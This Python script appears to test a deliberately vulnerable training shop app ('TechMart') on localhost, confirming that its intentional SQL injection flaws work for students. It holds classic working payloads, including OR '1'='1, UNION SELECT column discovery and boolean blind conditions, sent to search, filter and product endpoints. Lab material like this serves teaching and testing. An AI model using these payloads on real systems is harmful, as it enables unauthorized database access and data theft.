#!/usr/bin/env python3
"""
TechMart SQL Injection Vulnerability Test Script
Tests all intentional vulnerabilities to ensure they work as expected
"""

import requests
import time
from urllib.parse import quote

BASE_URL = "http://localhost:5000"


def print_test_header(test_name):
    """Print a formatted test header"""
    print("\n" + "=" * 70)
    print(f"Testing: {test_name}")
    print("=" * 70)


def test_error_based_sqli():
    """Test Level 1: Error-based SQL injection in search"""
    print_test_header("Level 1: Error-Based SQL Injection (Search)")

    payloads = [
        ("'", "Should trigger error"),
        ("' OR '1'='1", "Should return all products"),
        ("' UNION SELECT 1,2,3,4,5,6,7--", "Column count discovery"),
    ]

    for payload, description in payloads:
        print(f"\n→ Testing: {description}")
        print(f"   Payload: {payload}")

        response = requests.get(f"{BASE_URL}/search?q={quote(payload)}")
        print(f"   Status: {response.status_code}")
        print(f"   Response length: {len(response.text)} bytes")

        if response.status_code == 500:
            print("   ✓ Error triggered (vulnerability confirmed)")
        elif response.status_code == 200:
            print("   ✓ Query successful")
        else:
            print(f"   ✗ Unexpected status code: {response.status_code}")


def test_union_based_sqli():
    """Test Level 2: UNION-based SQL injection in filter"""
    print_test_header("Level 2: UNION-Based SQL Injection (Filter)")

    payloads = [
        ("price", "Normal sorting"),
        ("price DESC; --", "Modified order"),
        ("name UNION SELECT 1,2,3,4,5,6--", "UNION injection test"),
    ]

    for payload, description in payloads:
        print(f"\n→ Testing: {description}")
        print(f"   Payload: {payload}")

        response = requests.get(f"{BASE_URL}/products/filter?sort={quote(payload)}")
        print(f"   Status: {response.status_code}")
        print(f"   Response length: {len(response.text)} bytes")

        if response.status_code == 200:
            print("   ✓ Query accepted")
        else:
            print(f"   ✗ Query failed with status {response.status_code}")


def test_blind_boolean_sqli():
    """Test Level 3: Blind boolean-based SQL injection"""
    print_test_header("Level 3: Blind Boolean-Based SQL Injection (Product Info)")

    payloads = [
        ("1", "Normal query", None),
        ("1 AND 1=1", "True condition", None),
        ("1 AND 1=2", "False condition", None),
    ]

    responses = []

    for payload, description, expected in payloads:
        print(f"\n→ Testing: {description}")
        print(f"   Payload: {payload}")

        response = requests.get(f"{BASE_URL}/product/info?id={quote(payload)}")
        print(f"   Status: {response.status_code}")

        responses.append(response.text)

        if "Product Found" in response.text:
            print("   Result: Product EXISTS")
        elif "Not Found" in response.text:
            print("   Result: Product NOT FOUND")

    # Check if responses differ (indicates vulnerability)
    if responses[1] == responses[0]:
        print("\n✓ TRUE condition returns same as normal (good)")
    if responses[2] != responses[0]:
        print("✓ FALSE condition returns different (vulnerability confirmed)")
    else:
        print("✗ FALSE condition returns same (vulnerability may not be working)")


def test_time_based_blind_sqli():
    """Test Level 4: Time-based blind SQL injection"""
    print_test_header("Level 4: Time-Based Blind SQL Injection (Reviews)")

    print("\n→ Testing normal query")
    start = time.time()
    response = requests.get(f"{BASE_URL}/reviews/search?rating=5")
    normal_time = time.time() - start
    print(f"   Normal query time: {normal_time:.3f}s")

    print("\n→ Testing with SQLite delay")
    # SQLite doesn't have SLEEP(), but we can test that the endpoint accepts numeric input
    start = time.time()
    response = requests.get(f"{BASE_URL}/reviews/search?rating=5")
    delay_time = time.time() - start
    print(f"   Injection query time: {delay_time:.3f}s")

    print("\n   Note: SQLite doesn't support SLEEP(). Students will need to use")
    print("   heavy queries for timing attacks or use a different approach.")


def test_second_order_sqli():
    """Test Level 5: Second-order SQL injection"""
    print_test_header("Level 5: Second-Order SQL Injection (Profile)")

    print("\nThis vulnerability requires:")
    print("1. Login to the application")
    print("2. Update profile with malicious email")
    print("3. Admin views user report (payload executes)")
    print("\nManual testing recommended for this vulnerability.")


def run_all_tests():
    """Run all vulnerability tests"""
    print("\n" + "=" * 70)
    print("TechMart SQL Injection Vulnerability Test Suite")
    print("=" * 70)
    print(f"\nTesting application at: {BASE_URL}")
    print("\nEnsure the application is running before proceeding.")
    input("Press Enter to continue...")

    try:
        # Test server is running
        requests.get(BASE_URL, timeout=5)
    except requests.exceptions.RequestException as e:
        print(f"\n✗ Error: Cannot connect to {BASE_URL}")
        print(f"   Make sure the application is running with: python app.py")
        return

    # Run all tests
    test_error_based_sqli()
    test_union_based_sqli()
    test_blind_boolean_sqli()
    test_time_based_blind_sqli()
    test_second_order_sqli()

    print("\n" + "=" * 70)
    print("Testing Complete!")
    print("=" * 70)
    print("\nNext steps:")
    print("1. Review test results above")
    print("2. Use tools like sqlmap, Burp Suite for deeper testing")
    print("3. Check application logs for SQL queries")
    print("4. Practice exploitation techniques")


if __name__ == "__main__":
    run_all_tests()
